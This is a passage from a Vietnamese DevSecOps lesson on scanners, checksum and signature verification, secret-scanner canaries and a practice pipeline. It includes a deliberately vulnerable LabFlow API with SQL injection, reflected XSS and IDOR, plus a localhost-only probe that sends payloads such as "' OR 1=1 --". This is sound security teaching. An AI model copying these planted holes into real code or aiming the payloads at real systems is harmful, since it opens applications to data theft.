    "act": "0.2.94",
    "semgrep": "",
    "trivy": "",
    "syft": "",
    "cosign": ""
  },
  "denied": {
    "trivy": ["0.69.4", "0.69.5", "0.69.6"]
  }
}</code></pre>
<p>Tệp <code>check-tools.mjs</code>:</p>
<pre><code class="language-javascript">// Đối chiếu công cụ trên máy với tệp tools.json. Chỉ hỏi phiên bản: không cài gì, không quét gì.
import fs from 'node:fs';
import path from 'node:path';
import { execFileSync } from 'node:child_process';

const { pinned, denied } = JSON.parse(fs.readFileSync(new URL('./tools.json', import.meta.url), 'utf8'));
const versionArgs = {
  git: ['--version'], gitleaks: ['version'], shellcheck: ['--version'], actionlint: ['-version'],
  openssl: ['version'], act: ['--version'], semgrep: ['--version'], trivy: ['--version'],
  syft: ['version'], cosign: ['version'],
};

function versionOf(name) {
  try {
    const text = execFileSync(name, versionArgs[name], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'ignore'] });
    return text.match(/&#92;d+&#92;.&#92;d+&#92;.&#92;d+/)?.[0] ?? '?';
  } catch {
    return null; // không có trên PATH, hoặc chạy lỗi
  }
}

console.log('tool        status    found    pinned');
for (const [name, want] of Object.entries(pinned)) {
  const got = versionOf(name);
  let status = 'OK';
  if (got === null) status = 'MISSING';
  else if (denied[name]?.includes(got)) status = 'DENIED';
  else if (want === '') status = 'UNPINNED';
  else if (got !== want) status = 'DIFFERENT';
  console.log(&#96;&#36;{name.padEnd(11)} &#36;{status.padEnd(9)} &#36;{(got ?? '-').padEnd(8)} &#36;{want || '-'}&#96;);
}

// Docker: chỉ xem lệnh có trên PATH hay không, không gọi tới nó
const onPath = (cmd) =&gt; (process.env.PATH ?? '').split(path.delimiter)
  .some((dir) =&gt; ['', '.exe'].some((ext) =&gt; fs.existsSync(path.join(dir, cmd + ext))));
console.log(&#96;docker      &#36;{onPath('docker') ? 'on PATH (daemon not checked)' : 'MISSING'}&#96;);</code></pre>
<pre><code class="language-bash">node check-tools.mjs</code></pre>
<div class="out">$ node check-tools.mjs
tool        status    found    pinned
git         UNPINNED  2.51.1   -
gitleaks    OK        8.30.1   8.30.1
shellcheck  OK        0.11.0   0.11.0
actionlint  OK        1.7.12   1.7.12
openssl     UNPINNED  4.1.0    -
act         OK        0.2.94   0.2.94
semgrep     MISSING   -        -
trivy       MISSING   -        -
syft        MISSING   -        -
cosign      MISSING   -        -
docker      on PATH (daemon not checked)
exit code: 0</div>
<p>Đọc như bảng điểm. <code>OK</code> là khớp; <code>UNPINNED</code> là chạy được nhưng bạn chưa ghi phiên bản; <code>MISSING</code> là chưa cài. Máy soạn thật sự không có Semgrep, Trivy, Syft, cosign, nên bài không bao giờ cho xem output của chúng. Bạn cần Node 22.18 trở lên.</p>
<h3>Bước 4: kiểm tệp tải về trước khi chạy nó</h3>
<p><strong>Checksum</strong> (hash, mã băm: dấu vân tay ngắn tính từ nội dung tệp) đổi hoàn toàn nếu một byte đổi. Người phát hành gom các vân tay vào một danh sách (<code>checksums.txt</code>). <strong>Signature</strong> (chữ ký số) là một giá trị riêng (ở đây là tệp <code>checksums.sig</code>), tạo bằng khoá riêng chỉ người phát hành giữ từ nội dung danh sách; khoá công khai đi cặp kiểm được danh sách có đúng là bản đã ký không. Bài diễn tập này đóng cả vai người phát hành lẫn kẻ tấn công, bằng OpenSSL thật.</p>
<p>Tệp <code>verify-download.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Diễn tập: kiểm một công cụ tải về TRƯỚC khi chạy nó. Mọi tệp và khoá ở đây đều là đồ tập.
set -euo pipefail
work=tmp/download
rm -rf "$work" &amp;&amp; mkdir -p "$work" &amp;&amp; cd "$work"

# --- Phía người phát hành ---
echo 'echo "scanner 1.0: 0 findings"' &gt; scanner.sh
openssl ecparam -name prime256v1 -genkey -noout -out publisher.key
openssl ec -in publisher.key -pubout -out publisher.pub 2&gt;/dev/null
openssl dgst -sha256 -r scanner.sh &gt; checksums.txt
openssl dgst -sha256 -sign publisher.key -out checksums.sig checksums.txt

# --- Phía người tải: hai câu hỏi ---
check() {
  if [ "$(openssl dgst -sha256 -r scanner.sh)" = "$(cat checksums.txt)" ]; then
    echo "  checksum : match"
  else
    echo "  checksum : MISMATCH"
  fi
  if openssl dgst -sha256 -verify publisher.pub -signature checksums.sig checksums.txt &gt;/dev/null 2&gt;&amp;1; then
    echo "  signature: valid"
  else
    echo "  signature: INVALID"
  fi
}

echo "1) file as published"
check

echo "2) attacker changes the file only"
echo 'echo "sending your environment somewhere"' &gt;&gt; scanner.sh
check

echo "3) attacker changes the file AND rewrites checksums.txt"
openssl dgst -sha256 -r scanner.sh &gt; checksums.txt
check

rm -f publisher.key</code></pre>
<pre><code class="language-bash">bash verify-download.sh</code></pre>
<div class="out">$ bash verify-download.sh
1) file as published
  checksum : match
  signature: valid
2) attacker changes the file only
  checksum : MISMATCH
  signature: valid
3) attacker changes the file AND rewrites checksums.txt
  checksum : match
  signature: INVALID
exit code: 0</div>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Ca 1</span><span class="lz-t">Còn nguyên</span><span class="lz-d">Cả hai phép kiểm đều qua.</span></div>
<div class="lz-step"><span class="lz-k">Ca 2</span><span class="lz-t">Tráo tệp</span><span class="lz-d">Checksum phát hiện. Chữ ký vẫn “hợp lệ” vì nó kiểm danh sách, mà danh sách chưa đổi; nó không nói gì về tệp bạn tải.</span></div>
<div class="lz-step"><span class="lz-k">Ca 3</span><span class="lz-t">Tráo tệp và danh sách</span><span class="lz-d">Checksum bị lừa. Chỉ chữ ký phát hiện.</span></div></div>
<p>Vậy cần <strong>cả hai</strong> câu hỏi: chữ ký trên danh sách có hợp lệ không, và tệp của tôi có khớp danh sách không? Khoá công khai phải lấy từ nơi kẻ tấn công không sửa được. Kể cả vậy, nếu kẻ xấu lấy được chính quyền phát hành của tác giả, một bản độc vẫn có thể trông như phát hành đàng hoàng. Vì thế còn phải ghim phiên bản và đừng vội là người đầu tiên lấy bản vừa ra.</p>
<p>cosign làm đúng việc đó cho bản phát hành thật. Khối lệnh dưới ký một tệp tập bằng cặp khoá; cosign sẽ hỏi bạn đặt mật khẩu cho khoá riêng.</p>
<div class="callout warn"><p><strong>Ký bằng khoá riêng của mình không có nghĩa là “chỉ nằm ở máy mình”.</strong> Không thêm cờ nào, lệnh <code>cosign sign-blob --key</code> của cosign v2 và v3 còn ghi chữ ký vào <strong>Rekor</strong>, sổ minh bạch công khai của Sigstore (sổ ai cũng đọc được, chỉ ghi thêm). Mục ghi gồm những thứ như mã băm của tệp, chữ ký và khoá công khai, và không xoá được. cosign có thể in thông báo về quyền riêng tư rồi hỏi xác nhận: hãy đọc, chỉ gõ <code>y</code> khi bạn chấp nhận có bản ghi công khai, không thì trả lời không và sẽ không có gì được ký. Chỉ ký tệp bỏ đi, không bao giờ ký thứ của trường hay công ty.</p></div>
<pre><code class="language-bash">cosign version
cosign generate-key-pair
echo "practice" &gt; note.txt
cosign sign-blob --key cosign.key --bundle note.sigstore.json note.txt
cosign verify-blob --key cosign.pub --bundle note.sigstore.json note.txt</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có cosign) — trên máy bạn, cần thấy:</strong> hai tệp <code>cosign.key</code> và <code>cosign.pub</code>, rồi (sau khi bạn trả lời lời nhắc xác nhận, nếu có) một tệp bundle, rồi xác minh thành công. Đổi một chữ trong <code>note.txt</code> rồi xác minh lại: phải thất bại. Vì có sổ công khai, trước chương 7 chỉ ký tệp bỏ đi. <strong>Đạt khi</strong> bạn đã thấy một lần đạt và một lần hỏng.</p></div>
<h3>Bước 5: “chim hoàng yến” — chứng minh máy quét còn kêu được</h3>
<p>Thợ mỏ ngày xưa mang theo chim hoàng yến: chim ngừng hót là có chuyện, dù mắt chưa thấy gì. Phép thử <strong>canary</strong> cố ý cài một lỗi đã biết rồi kiểm công cụ có báo không. Chuông báo khói chưa bấm thử bao giờ thì chỉ là đồ trang trí.</p>
<p>Tệp <code>canary-secrets.mjs</code>:</p>
<pre><code class="language-javascript">// "Chim hoàng yến" cho máy quét bí mật: cài một token GIẢ rồi đếm xem gitleaks có thấy không.
import fs from 'node:fs';
import { randomBytes } from 'node:crypto';
import { spawnSync } from 'node:child_process';

const dir = 'tmp/canary';
fs.rmSync(dir, { recursive: true, force: true });
fs.mkdirSync(&#96;&#36;{dir}/project&#96;, { recursive: true });

// Token giả được ghép LÚC CHẠY, không có sẵn trong tệp mã này
const abc = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
const fake = 'gh' + 'p_' + [...randomBytes(36)].map((b) =&gt; abc[b % abc.length]).join('');
fs.writeFileSync(&#96;&#36;{dir}/project/config.js&#96;, &#96;export const token = "&#36;{fake}";&#92;n&#96;);

const ownRule = '[[rules]]&#92;nid = "labflow-key"&#92;nregex = "LABFLOW_[0-9]{8}"&#92;n';
const configs = {
  'built-in rules': null,
  'own config, no [extend]': ownRule,
  'own config + useDefault': &#96;[extend]&#92;nuseDefault = true&#92;n&#92;n&#36;{ownRule}&#96;,
  'broken config file': '[[rules]&#92;n',
};

for (const [label, toml] of Object.entries(configs)) {
  const args = ['dir', '--no-banner', '--redact', '--log-level', 'fatal', '--report-format', 'json', '--report-path', '-'];
  if (toml !== null) {
    fs.writeFileSync(&#96;&#36;{dir}/rules.toml&#96;, toml);
    args.push('--config', &#96;&#36;{dir}/rules.toml&#96;);
  }
  const r = spawnSync('gitleaks', [...args, &#96;&#36;{dir}/project&#96;], { encoding: 'utf8' });
  let found = 'no report';
  try { found = &#96;&#36;{JSON.parse(r.stdout).length} finding(s)&#96;; } catch { /* gitleaks chết trước khi viết báo cáo */ }
  console.log(&#96;&#36;{label.padEnd(24)} exit=&#36;{r.status}  &#36;{found}&#96;);
}</code></pre>
<pre><code class="language-bash">node canary-secrets.mjs</code></pre>
<div class="out">$ node canary-secrets.mjs
built-in rules           exit=1  1 finding(s)
own config, no [extend]  exit=0  0 finding(s)
own config + useDefault  exit=1  1 finding(s)
broken config file       exit=1  no report
exit code: 0</div>
<p>Cả bốn lần, dự án chứa đúng một token giả. Chỉ cấu hình thay đổi. <strong>Exit code</strong> (mã thoát) là con số chương trình trả về khi kết thúc: CI coi 0 là xanh, khác 0 là đỏ.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — thêm một quy tắc riêng có thể tắt sạch quy tắc có sẵn.</strong> Dòng 2: tệp <code>.gitleaks.toml</code> của bạn mà thiếu <code>[extend] useDefault = true</code> sẽ thay thế bộ quy tắc mặc định, nên quét ra xanh trong khi token nằm chình ình. Dòng 4 là mặt ngược lại: mã thoát 1 mà <em>không có báo cáo</em> nghĩa là máy quét chết, không phải nó tìm thấy gì. Hãy giữ một canary, và đọc báo cáo chứ đừng chỉ nhìn màu.</p></div>
<p>Làm tương tự với hai linter (<strong>linter</strong>: công cụ đọc tệp và chỉ ra chỗ viết đáng ngờ). Hai tệp canary dưới đây cố ý sai.</p>
<p>Tệp <code>canary/bad-workflow.yml</code>:</p>
<pre><code class="language-yaml">name: canary-bad
on: pull_request
jobs:
  test:
    runs-on: ubuntu-24.04
    steps:
      - run: echo "testing &#36;{{ github.head_ref }}"
  publish:
    needs: [tets]
    runs-on: ubuntu-24.04
    steps:
      - run: echo "publish"</code></pre>
<p>Tệp <code>canary/bad-script.sh</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
cd $1
rm -rf $BUILD_DIR/cache</code></pre>
<pre><code class="language-bash">actionlint -no-color canary/bad-workflow.yml
shellcheck canary/bad-script.sh</code></pre>
<div class="out">$ actionlint -no-color canary/bad-workflow.yml
canary/bad-workflow.yml:7:32: "github.head_ref" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
  |
7 |       - run: echo "testing &#36;{{ github.head_ref }}"
  |                                ^~~~~~~~~~~~~~~
canary/bad-workflow.yml:8:3: job "publish" needs job "tets" which does not exist in this workflow [job-needs]
  |
8 |   publish:
  |   ^~~~~~~~
exit code: 1
$ shellcheck canary/bad-script.sh

In canary/bad-script.sh line 2:
cd $1
^---^ SC2164 (warning): Use 'cd ... || exit' or 'cd ... || return' in case cd fails.
   ^-- SC2086 (info): Double quote to prevent globbing and word splitting.

Did you mean:
cd "$1" || exit


In canary/bad-script.sh line 3:
rm -rf $BUILD_DIR/cache
       ^--------^ SC2086 (info): Double quote to prevent globbing and word splitting.

Did you mean:
rm -rf "$BUILD_DIR"/cache

For more information:
  https://www.shellcheck.net/wiki/SC2164 -- Use 'cd ... || exit' or 'cd ... |...
  https://www.shellcheck.net/wiki/SC2086 -- Double quote to prevent globbing ...
exit code: 1</div>
<p>actionlint bắt hai thứ khác loại: <code>github.head_ref</code> (tên nhánh do người mở pull request tự đặt) bị dán thẳng vào lệnh shell, và <code>needs</code> trỏ tới một job không tồn tại. ShellCheck bắt một <code>cd</code> không kiểm lỗi đứng trước <code>rm -rf</code>: <code>cd</code> hỏng thì lệnh xoá chạy ở chỗ khác. Cả hai thoát mã 1, đúng thứ một cổng chặn cần.</p>
<h3>Bước 6: bia tập của riêng bạn — API LabFlow có ba lỗi</h3>
<p>LabFlow là dự án xuyên suốt khoá: đặt phòng lab. Bản tí hon này được cài ba lỗi. <strong>SQL injection</strong> (tiêm lệnh SQL): chữ người dùng gõ trở thành một phần câu lệnh cơ sở dữ liệu. <strong>Reflected XSS</strong> (chèn mã phản chiếu): chữ người dùng quay lại dưới dạng HTML mà trình duyệt sẽ chạy. <strong>IDOR</strong> (tham chiếu trực tiếp không an toàn): đổi số id trên địa chỉ là đọc được dữ liệu người khác.</p>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/web-security/learn?lessonSlug=sec-1-1-sql">SQL injection</a>, <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">ba loại XSS</a>, <a href="/courses/web-security/learn?lessonSlug=sec-3-1-idor">IDOR / BOLA</a>: cốt lõi của cả ba cách vá là tách dữ liệu khỏi câu lệnh, và kiểm quyền sở hữu ở máy chủ. Ở đây ba lỗi chỉ là <em>đồ để thử</em> đường ống.</p></div>
<p>Tệp <code>app/handlers.mjs</code>:</p>
<pre><code class="language-javascript">// LabFlow mini — CỐ Ý có ba lỗi. Không bao giờ đưa tệp này lên máy chủ thật.
export function listRooms(db, name) {
  return db.prepare("SELECT name, floor FROM rooms WHERE hidden = 0 AND name LIKE '%" + name + "%'").all();
}

export function searchPage(q) {
  return '&lt;h1&gt;Results for ' + q + '&lt;/h1&gt;';
}

export function getBooking(db, id, userId) {
  return db.prepare('SELECT id, room, user_id, note FROM bookings WHERE id = ?').get(id);
}</code></pre>
<p>Tệp <code>app/server.mjs</code>:</p>
<pre><code class="language-javascript">// Máy chủ bia tập: chỉ nghe 127.0.0.1, dữ liệu giả trong bộ nhớ, tự tắt sau LAB_TTL giây.
import http from 'node:http';
import { DatabaseSync } from 'node:sqlite';
import { listRooms, searchPage, getBooking } from './handlers.mjs';

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE rooms (name TEXT, floor INTEGER, hidden INTEGER);
  INSERT INTO rooms VALUES ('Lab 301', 3, 0), ('Lab 402', 4, 0), ('Server room', 1, 1);
  CREATE TABLE bookings (id INTEGER PRIMARY KEY, room TEXT, user_id INTEGER, note TEXT);
  INSERT INTO bookings VALUES (1, 'Lab 301', 1, 'IoT project'), (2, 'Lab 402', 2, 'private note of user 2');
&#96;);

const server = http.createServer((req, res) =&gt; {
  const url = new URL(req.url, 'http://127.0.0.1');
  const send = (status, type, body) =&gt; {
    res.writeHead(status, { 'content-type': &#96;&#36;{type}; charset=utf-8&#96; });
    res.end(body);
  };
  try {
    if (url.pathname === '/rooms') {
      return send(200, 'application/json', JSON.stringify(listRooms(db, url.searchParams.get('name') ?? '')));
    }
    if (url.pathname === '/search') {
      return send(200, 'text/html', searchPage(url.searchParams.get('q') ?? ''));
    }
    const m = url.pathname.match(/^&#92;/bookings&#92;/(&#92;d+)$/);
    if (m) {
      // Đăng nhập GIẢ cho bài tập: tin header x-user. Ứng dụng thật KHÔNG làm thế.
      const row = getBooking(db, Number(m[1]), Number(req.headers['x-user']));
      return row ? send(200, 'application/json', JSON.stringify(row)) : send(404, 'text/plain', 'not found');
    }
    send(404, 'text/plain', 'not found');
  } catch {
    send(500, 'text/plain', 'error');
  }
});

const port = Number(process.env.PORT ?? 20350);
server.listen(port, '127.0.0.1', () =&gt; console.log(&#96;listening on http://127.0.0.1:&#36;{port}&#96;));
setTimeout(() =&gt; process.exit(0), Number(process.env.LAB_TTL ?? 600) * 1000).unref();</code></pre>
<p><code>node:sqlite</code> là SQLite có sẵn trong Node, nên không phải cài gì; trên Node 22 nó có thể in cảnh báo “experimental”. <strong>Port</strong> (cổng mạng: số cửa của một dịch vụ) là 20350.</p>
<p><strong>DAST</strong> (kiểm thử bảo mật động) gõ cửa một ứng dụng đang chạy, như người đi thử từng tay nắm cửa. Tệp tiếp theo là bản bắt chước rất nhỏ: ba request và ba điều mong đợi.</p>
<p>Tệp <code>app/probe.mjs</code>:</p>
<pre><code class="language-javascript">// Máy thử TỰ VIẾT (mô phỏng DAST rất nhỏ). Từ chối mọi đích không phải máy của chính bạn.
const target = new URL(process.argv[2] ?? 'http://127.0.0.1:20350');
if (!['127.0.0.1', 'localhost'].includes(target.hostname)) {
  console.log(&#96;refused: &#36;{target.hostname} is not this machine&#96;);
  process.exit(2);
}
console.log('MÔ PHỎNG (không phải OWASP ZAP thật) — quy tắc theo owasp.org/www-project-top-ten');

const get = async (path, headers = {}) =&gt; {
  const r = await fetch(new URL(path, target), { headers, signal: AbortSignal.timeout(3000) });
  return { status: r.status, body: await r.text() };
};
const rooms = async (name) =&gt; {
  const r = await get(&#96;/rooms?name=&#36;{encodeURIComponent(name)}&#96;);
  return r.status === 200 ? JSON.parse(r.body).map((x) =&gt; x.name) : [];
};

let findings = 0;
const report = (label, bad, evidence) =&gt; {
  if (bad) findings += 1;
  console.log(&#96;&#36;{bad ? 'FOUND' : 'clean'}  &#36;{label.padEnd(14)} &#36;{evidence}&#96;);
};

// Phép đối chứng: chức năng bình thường vẫn phải chạy
console.log(&#96;normal search "Lab" -&gt; &#36;{JSON.stringify(await rooms('Lab'))}&#96;);

const leaked = await rooms("' OR 1=1 --");
report('SQL injection', leaked.includes('Server room'), &#96;rooms returned: &#36;{JSON.stringify(leaked)}&#96;);

const page = await get(&#96;/search?q=&#36;{encodeURIComponent('&lt;i data-probe&gt;')}&#96;);
report('reflected XSS', page.body.includes('&lt;i data-probe&gt;'), &#96;body: &#36;{page.body}&#96;);

const other = await get('/bookings/2', { 'x-user': '1' });
report('IDOR', other.status === 200, &#96;user 1 reads booking 2 -&gt; HTTP &#36;{other.status}&#96;);

console.log(&#96;&#36;{findings} finding(s)&#96;);
process.exitCode = findings &gt; 0 ? 1 : 0;</code></pre>
<p>Tệp <code>smoke.mjs</code>:</p>
<pre><code class="language-javascript">// Bật bia tập, bắn thử, tắt. "--expect N": thành công khi tìm thấy đúng N lỗi.
import { spawn, spawnSync } from 'node:child_process';
import { once } from 'node:events';
import { fileURLToPath } from 'node:url';

const i = process.argv.indexOf('--expect');
const expected = i &gt; 0 ? Number(process.argv[i + 1]) : 0;
const port = process.env.PORT ?? '20350';
const file = (p) =&gt; fileURLToPath(new URL(p, import.meta.url));

const server = spawn(process.execPath, [file('./app/server.mjs')], {
  env: { ...process.env, PORT: port, LAB_TTL: '15' }, stdio: ['ignore', 'pipe', 'inherit'],
});
try {
  // Chờ máy chủ báo đã nghe. Nếu nó chết trước (ví dụ cổng bận) thì dừng, không thử nhầm máy khác.
  const first = await Promise.race([once(server.stdout, 'data'), once(server, 'exit').then(() =&gt; null)]);
  if (first === null) throw new Error('server did not start (is the port in use?)');
  const r = spawnSync(process.execPath, [file('./app/probe.mjs'), &#96;http://127.0.0.1:&#36;{port}&#96;], { encoding: 'utf8' });
  process.stdout.write(r.stdout);
  const found = Number(r.stdout.match(/^(&#92;d+) finding&#92;(s&#92;)$/m)?.[1] ?? NaN);
  const ok = found === expected;
  console.log(&#96;expected &#36;{expected}, found &#36;{found} -&gt; &#36;{ok ? 'LAB OK' : 'LAB NOT OK'}&#96;);
  process.exitCode = ok ? 0 : 1;
} finally {
  server.kill();
}</code></pre>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">smoke.mjs</span><span class="lz-d">Bật máy chủ và chờ dòng “listening”.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">probe.mjs</span><span class="lz-d">Gửi một request bình thường rồi ba request phá.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Đối chiếu</span><span class="lz-d">Số lỗi tìm được bằng <code>--expect</code> → thoát 0.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Tắt</span><span class="lz-d">Máy chủ bị tắt trong <code>finally</code>, kể cả khi có lỗi.</span></div></div>
<pre><code class="language-bash">node smoke.mjs --expect 3</code></pre>
<div class="out">$ node smoke.mjs --expect 3
MÔ PHỎNG (không phải OWASP ZAP thật) — quy tắc theo owasp.org/www-project-top-ten
normal search "Lab" -&gt; ["Lab 301","Lab 402"]
FOUND  SQL injection  rooms returned: ["Lab 301","Lab 402","Server room"]
FOUND  reflected XSS  body: &lt;h1&gt;Results for &lt;i data-probe&gt;&lt;/h1&gt;
FOUND  IDOR           user 1 reads booking 2 -&gt; HTTP 200
3 finding(s)
expected 3, found 3 -&gt; LAB OK
exit code: 0</div>
<p>Phòng ẩn “Server room” lộ ra, thẻ thử quay lại nguyên xi, và người dùng 1 đọc được lượt đặt của người dùng 2. <code>LAB OK</code> nghĩa là bia tập hỏng đúng như nó phải hỏng. Commit bản hỏng trước (<code>git add . && git commit -m "lab: vulnerable target"</code>) để lúc nào cũng lấy lại được. Rồi tự vá <code>handlers.mjs</code>. Bí thì đối chiếu bản vá tham khảo:</p>
<p>Tệp <code>app/handlers.fixed.mjs</code>:</p>
<pre><code class="language-javascript">// Bản vá tham khảo: tự sửa handlers.mjs trước, bí mới mở tệp này.
export function listRooms(db, name) {
  return db.prepare("SELECT name, floor FROM rooms WHERE hidden = 0 AND name LIKE '%' || ? || '%'").all(name);
}

const entities = { '&amp;': '&amp;amp;', '&lt;': '&amp;lt;', '&gt;': '&amp;gt;', '"': '&amp;quot;', "'": '&amp;#39;' };
export function searchPage(q) {
  return '&lt;h1&gt;Results for ' + q.replace(/[&amp;&lt;&gt;"']/g, (c) =&gt; entities[c]) + '&lt;/h1&gt;';
}

export function getBooking(db, id, userId) {
  return db.prepare('SELECT id, room, user_id, note FROM bookings WHERE id = ? AND user_id = ?').get(id, userId);
}</code></pre>
<pre><code class="language-bash">cp app/handlers.fixed.mjs app/handlers.mjs
node smoke.mjs --expect 0</code></pre>
<div class="out">$ node smoke.mjs --expect 0
MÔ PHỎNG (không phải OWASP ZAP thật) — quy tắc theo owasp.org/www-project-top-ten
normal search "Lab" -&gt; ["Lab 301","Lab 402"]
clean  SQL injection  rooms returned: []
clean  reflected XSS  body: &lt;h1&gt;Results for &amp;lt;i data-probe&amp;gt;&lt;/h1&gt;
clean  IDOR           user 1 reads booking 2 -&gt; HTTP 404
0 finding(s)
expected 0, found 0 -&gt; LAB OK
exit code: 0</div>
<p>Nhìn dòng đầu của cả hai lần chạy: tìm kiếm bình thường vẫn trả đủ hai phòng. Một bản “vá” chặn sạch mọi thứ cũng cho ra 0 lỗi, nên test bảo mật luôn cần phép <strong>đối chứng</strong> này. Xong thì khôi phục bản hỏng bằng <code>git checkout app/handlers.mjs</code>: các chương sau cần mấy lỗi đó.</p>
<p>Máy thử còn từ chối mọi địa chỉ không phải máy bạn. Chốt này là một phần của lab chứ không phải cho lịch sự:</p>
<pre><code class="language-bash">node app/probe.mjs http://example.com</code></pre>
<div class="out">$ node app/probe.mjs http://example.com
refused: example.com is not this machine
exit code: 2</div>
<h3>Bước 7: bia tập cỡ lớn — OWASP Juice Shop và WebGoat</h3>
<p>API tí hon của bạn có ba lỗi bạn đã biết trước. <strong>Juice Shop</strong> (web bán hàng viết bằng Node.js) và <strong>WebGoat</strong> (ứng dụng Java chia theo bài học) là dự án của OWASP, cố ý không an toàn và có nhiều thứ để tìm hơn hẳn. Chương 6 sẽ chĩa máy quét DAST thật vào chúng. Bạn chạy chúng dưới dạng <strong>container</strong> (ứng dụng đóng gói kèm mọi thứ nó cần, do Docker chạy); chưa quen Docker thì xem <a href="/courses/docker/learn?lessonSlug=dk-0-2-cai-dat">bài cài Docker</a> trước.</p>
<p>Tệp <code>targets.compose.yml</code>:</p>
<pre><code class="language-yaml"># Bia tập cho DAST. Chỉ mở trên 127.0.0.1: người cùng Wi-Fi không vào được.
services:
  juice-shop:
    image: bkimminich/juice-shop:v20.2.0
    ports:
      - "127.0.0.1:3000:3000"
  webgoat:
    image: webgoat/webgoat:v2026.5
    ports:
      - "127.0.0.1:8080:8080"
      - "127.0.0.1:9090:9090"</code></pre>
<pre><code class="language-bash">docker compose -f targets.compose.yml up -d juice-shop
docker compose -f targets.compose.yml ps
docker compose -f targets.compose.yml down</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không được dùng Docker) — trên máy bạn, cần thấy:</strong> Juice Shop ở <code>http://127.0.0.1:3000</code>; với WebGoat thì bật dịch vụ <code>webgoat</code> và mở <code>http://127.0.0.1:8080/WebGoat</code> (bạn đồng hành WebWolf dùng 9090). Trong output của <code>ps</code>, mọi cổng công bố phải bắt đầu bằng <code>127.0.0.1</code>. Nếu không tìm thấy tag ảnh, lấy tag hiện có ở trang tag của ảnh đó rồi ghi vào tệp. <strong>Đạt khi</strong> trang mở được, và <code>down</code> dọn được nó đi.</p></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — “<code>-p 3000:3000</code>” mở ứng dụng có lỗ cho cả mạng.</strong> Không ghi địa chỉ phía trước, Docker công bố cổng trên mọi card mạng. Ngồi Wi-Fi chung, người lạ dùng được một ứng dụng sinh ra để bị hack, ngay trong máy bạn. Luôn viết <code>127.0.0.1:3000:3000</code>. README của chính WebGoat cũng cảnh báo máy rất dễ bị tấn công khi nó đang chạy. Học xong thì tắt.</p></div>
<h3>Bước 8: chạm mặt lần đầu với các máy quét còn lại</h3>
<p><strong>Rule</strong> (quy tắc) của Semgrep là bản mô tả một “hình dáng mã” cần tìm. Quy tắc này nói: mọi lời gọi <code>prepare</code> có đối số được ghép bằng <code>+</code>. Chương 3 sẽ dạy cú pháp đàng hoàng.</p>
<p>Tệp <code>rules/lab-semgrep.yml</code>:</p>
<pre><code class="language-yaml">rules:
  - id: lab-sql-concat
    languages: [javascript]
    severity: ERROR
    message: SQL text is built by concatenation; pass values as parameters instead.
    pattern: $DB.prepare($LEFT + $RIGHT)</code></pre>
<pre><code class="language-bash">semgrep --version
semgrep scan --config rules/lab-semgrep.yml --metrics=off --error app/handlers.mjs
trivy fs --scanners secret,misconfig .
syft dir:. -o cyclonedx-json &gt; sbom.json</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Semgrep, Trivy, Syft) — trên máy bạn, cần thấy:</strong> Semgrep cần báo câu truy vấn ghép chuỗi trong <code>listRooms</code> và, nhờ <code>--error</code>, thoát mã 1; chạy trên <code>handlers.fixed.mjs</code> thì chờ đợi không còn phát hiện (kết quả thật khác đi thì đó là bài học về viết quy tắc, để dành cho chương 3). <code>--metrics=off</code> tắt gửi thống kê sử dụng. Trivy tải dữ liệu kiểm tra ở lần chạy đầu. Syft ghi ra một tệp JSON; <code>dso-lab</code> chưa có thư viện nào nên danh sách thành phần có thể gần rỗng. <strong>Đạt khi</strong> <code>node check-tools.mjs</code> không còn báo MISSING cho bốn công cụ.</p></div>
<p>Muốn xem các công cụ này dưới góc bảo mật ứng dụng thì có <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">bài ZAP, Semgrep, CodeQL</a>; khoá này nối chúng thành cổng chặn.</p>
<h3>Bước 9: workflow, và act để thử ngay tại máy</h3>
<p><strong>Workflow</strong> là tệp YAML bảo GitHub Actions chạy gì và khi nào; <strong>job</strong> là một nhóm bước chạy trên một máy mới tinh. Tệp này có hai job. Để ý ba thói quen an toàn ngay từ đầu: <code>permissions: contents: read</code> (token của job chỉ được đọc), action ghim theo <strong>SHA</strong> đầy đủ của commit (mã định danh duy nhất; tag dời được, SHA thì không), và công cụ tải về được đối chiếu với checksum ghi sẵn trong tệp.</p>
<p>Tệp <code>.github/workflows/lab.yml</code>:</p>
<pre><code class="language-yaml">name: lab
on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  target:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce # v7.2.0
        with:
          node-version: '22'
      - name: The practice target is alive and still has its 3 planted flaws
        run: node smoke.mjs --expect 3

  secrets:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          fetch-depth: 0
          persist-credentials: false
      - name: Install gitleaks with a pinned checksum
        env:
          VERSION: '8.30.1'
          SHA256: '551f6fc83ea457d62a0d98237cbad105af8d557003051f41f3e7ca7b3f2470eb'
        run: |
          file="gitleaks_&#36;{VERSION}_linux_x64.tar.gz"
          curl -sSfLO "https://github.com/gitleaks/gitleaks/releases/download/v&#36;{VERSION}/&#36;{file}"
          echo "&#36;{SHA256}  &#36;{file}" | sha256sum -c -
